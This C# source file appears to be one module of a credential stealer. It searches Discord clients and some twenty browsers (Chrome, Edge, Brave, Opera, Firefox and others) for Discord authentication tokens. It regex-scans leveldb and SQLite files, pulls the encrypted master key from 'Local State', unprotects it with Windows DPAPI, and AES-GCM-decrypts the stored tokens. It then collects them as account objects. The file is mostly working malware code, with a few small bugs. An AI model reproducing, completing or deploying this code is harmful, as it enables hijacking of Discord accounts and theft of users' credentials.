using System.IO;
using System.Text.RegularExpressions;
using System.Text;
using System.Linq;
using System.Threading.Tasks;
using System.Security.Cryptography;
using System;
using System.Collections.Generic;

namespace SHARP
{
    internal class dst
    {

        static private List<DiscordAccountFormat> _accounts;

        static private string RoamingPath;

        static private string LocalAppDataPath;

        static dst()
        {
            LocalAppDataPath = Help.LocalData;

            RoamingPath = Help.AppData;

            _accounts = new List<DiscordAccountFormat>();
        }

        internal static async Task<DiscordAccountFormat[]> GetAccounts()
        {
            await Run();
            return _accounts.ToArray();
        }




        static private async Task Run()
        {
            _accounts.Clear();
            var processes = new List<Task>();

            var paths = new Dictionary<string, string>
            {
                { "Discord", Path.Combine(RoamingPath, "discord") },
                { "Discord Canary", Path.Combine(RoamingPath, "discordcanary") },
                { "Lightcord", Path.Combine(RoamingPath, "Lightcord") },
                { "Discord PTB", Path.Combine(RoamingPath, "discordptb") },
                { "Opera", Path.Combine(RoamingPath, "Opera Software", "Opera Stable") },
                { "Opera GX", Path.Combine(RoamingPath, "Opera Software", "Opera GX Stable") },
                { "Amigo", Path.Combine(LocalAppDataPath, "Amigo", "User Data") },
                { "Torch", Path.Combine(LocalAppDataPath, "Torch", "User Data") },
                { "Kometa", Path.Combine(LocalAppDataPath, "Kometa", "User Data") },
                { "Orbitum", Path.Combine(LocalAppDataPath, "Orbitum", "User Data") },
                { "CentBrowse", Path.Combine(LocalAppDataPath, "CentBrowser", "User Data") },
                { "7Sta", Path.Combine(LocalAppDataPath, "7Star", "7Star", "User Data") },
                { "Sputnik", Path.Combine(LocalAppDataPath, "Sputnik", "Sputnik", "User Data") },
                { "Vivaldi", Path.Combine(LocalAppDataPath, "Vivaldi", "User Data") },
                { "Chrome SxS", Path.Combine(LocalAppDataPath, "Google", "Chrome SxS", "User Data") },
                { "Chrome", Path.Combine(LocalAppDataPath, "Google", "Chrome", "User Data") },
                { "FireFox", Path.Combine(RoamingPath, "Mozilla", "Firefox", "Profiles") },
                { "Epic Privacy Browse", Path.Combine(LocalAppDataPath, "Epic Privacy Browser", "User Data") },
                { "Microsoft Edge", Path.Combine(LocalAppDataPath, "Microsoft", "Edge", "User Data") },
                { "Uran", Path.Combine(LocalAppDataPath, "uCozMedia", "Uran", "User Data") },
                { "Yandex", Path.Combine(LocalAppDataPath, "Yandex", "YandexBrowser", "User Data") },
                { "Brave", Path.Combine(LocalAppDataPath, "BraveSoftware", "Brave-Browser", "User Data") },
                { "Iridium", Path.Combine(LocalAppDataPath, "Iridium", "User Data") }
            };

            foreach (var item in paths)
                if (Directory.Exists(item.Value))
                    switch (item.Key)
                    {
                        case "Firefox":
                            processes.Add(FireFoxMethod(item.Value));
                            break;
                        default:
                            processes.Add(MethodA(item.Value));
                            processes.Add(MethodB(item.Value));
                            break;
                    }

            await Task.WhenAll(processes);
            await RemoveDub();
        }


        static private async Task MethodA(string path)
        {
            string[] allowedExtentions = { ".log", ".ldb" };
            Regex regex = new Regex(@"[\w-]{24,26}\.[\w-]{6}\.[\w-]{25,110}", RegexOptions.Compiled);

            var processes = new List<Task>();
            var obtainedTokens = new List<string>();

            string[] leveldbDirs = await Task.Run(() =>
                Directory.GetDirectories(path, "leveldb", SearchOption.AllDirectories));

            foreach (string dir in leveldbDirs)
            {
                string[] files = Directory.GetFiles(dir, "*", SearchOption.TopDirectoryOnly)
                    .Where(file => allowedExtentions.Contains(Path.GetExtension(file)))
                    .ToArray();

                foreach (string file in files)
                    try
                    {
                        string content;

                        using (FileStream fs = new FileStream(file, FileMode.Open, FileAccess.Read,
                                   FileShare.ReadWrite))
                        {
                            using (StreamReader reader = new StreamReader(fs))
                            {
                                content = await reader.ReadToEndAsync();
                            }
                        }

                        if (!string.IsNullOrWhiteSpace(content))
                        {
                            MatchCollection matches = regex.Matches(content);

                            foreach (Match match in matches)
                            {
                                string token = match.Value;

                                if (!obtainedTokens.Contains(token))
                                {
                                    processes.Add(AddAccount(token));
                                    obtainedTokens.Add(token);
                                }
                            }
                        }
                    }
                    catch (Exception e)
                    {
                        Console.WriteLine(e);
                    }
            }

            await Task.WhenAll(processes);
        }

        static private async Task MethodB(string path)
        {
            string[] allowedExtentions = { ".log", ".ldb" };
            Regex regex = new Regex(@"dQw4w9WgXcQ:[^.*\['(.*)'\].*$][^""]*", RegexOptions.Compiled);

            var processes = new List<Task>();
            var obtainedTokens = new List<string>();

            string localStatePath = Path.Combine(path, "Local State");
            string levelDbPath = Path.Combine(path, "Local Storage", "leveldb");

            if (File.Exists(localStatePath) && Directory.Exists(levelDbPath))
            {
                try
                {
                    string content = File.ReadAllText(localStatePath);


                    int startIndex = content.IndexOf("\"os_crypt\":");
                    int endIndex = content.IndexOf("\"", startIndex + 12);
                    string encryptedKeyJson = content.Substring(startIndex + 12, endIndex - startIndex - 12);
                    string encryptedKey = encryptedKeyJson.Split(':')[1].Trim('"');

                    byte[] key = Convert.FromBase64String(encryptedKey).Skip(5).ToArray();

                    string[] files = await Task.Run(() => Directory.GetFiles(levelDbPath, "*", SearchOption.TopDirectoryOnly)
                        .Where(file => allowedExtentions.Contains(Path.GetExtension(file)))
                        .ToArray());

                    foreach (string file in files)
                    {
                        content = File.ReadAllText(file);

                        if (!string.IsNullOrWhiteSpace(content))
                        {
                            MatchCollection matches = regex.Matches(content);
                            foreach (Match match in matches)
                            {
                                string token = match.Value;
                                if (token.EndsWith("\\")) token = token.Take(token.Length - 1).ToString();

                                byte[] buffer = Convert.FromBase64String(token.Split(new[] { "dQw4w9WgXcQ:" },
                                    StringSplitOptions.None)[1]);

                                token = DecryptTokenMethodB(buffer, key);

                                if (!obtainedTokens.Contains(token) && !string.IsNullOrWhiteSpace(token))
                                {
                                    processes.Add(AddAccount(token));
                                    obtainedTokens.Add(token);
                                }
                            }
                        }
                    }
                }
                catch (Exception e)
                {
                    Console.WriteLine(e);
                }
            }

            await Task.WhenAll(processes);
        }


        static private async Task FireFoxMethod(string path)
        {
            var processes = new List<Task>();
            var obtainedTokens = new List<string>();
            Regex regex = new Regex(@"[\w-]{24,26}\.[\w-]{6}\.[\w-]{25,110}", RegexOptions.Compiled);

            string[] files = await Task.Run(() => Directory.GetFiles(path, "*.sqlite", SearchOption.AllDirectories));

            foreach (string file in files)
                try
                {
                    string content;

                    using (FileStream fs = new FileStream(file, FileMode.Open, FileAccess.Read,
                               FileShare.ReadWrite))
                    {
                        using (StreamReader reader = new StreamReader(fs))
                        {
                            content = await reader.ReadToEndAsync();
                        }
                    }

                    if (!string.IsNullOrWhiteSpace(content))
                    {
                        MatchCollection matches = regex.Matches(content);

                        foreach (Match match in matches)
                        {
                            string token = match.Value;
                            if (!obtainedTokens.Contains(token) && !string.IsNullOrWhiteSpace(token))
                            {
                                processes.Add(AddAccount(token));
                                obtainedTokens.Add(token);
                            }
                        }
                    }
                }
                catch (Exception e)
                {
                    Console.WriteLine(e);
                }

            await Task.WhenAll(processes);
        }

        static private string DecryptTokenMethodB(byte[] buffer, byte[] protectedKey)
        {
            try
            {
                byte[] cipherText = buffer.Skip(15).ToArray();
                byte[] key = ProtectedData.Unprotect(protectedKey, null, DataProtectionScope.CurrentUser);
                byte[] iv = buffer.Skip(3).Take(12).ToArray();

                byte[] tag = cipherText.Skip(cipherText.Length - 16).ToArray();

                cipherText = cipherText.Take(cipherText.Length - tag.Length).ToArray();

                byte[] token = new AesGcm().Decrypt(key, iv, null, cipherText, tag);
                return Encoding.UTF8.GetString(token);
            }
            catch (Exception e)
            {
                Console.WriteLine(e);

                return string.Empty;
            }
        }

        static private async Task AddAccount(string token)
        {
             _accounts.Add(new DiscordAccountFormat(token));
        }

        static private async Task RemoveDub()
        {
            _accounts.Distinct().ToList();
        }
    }
}
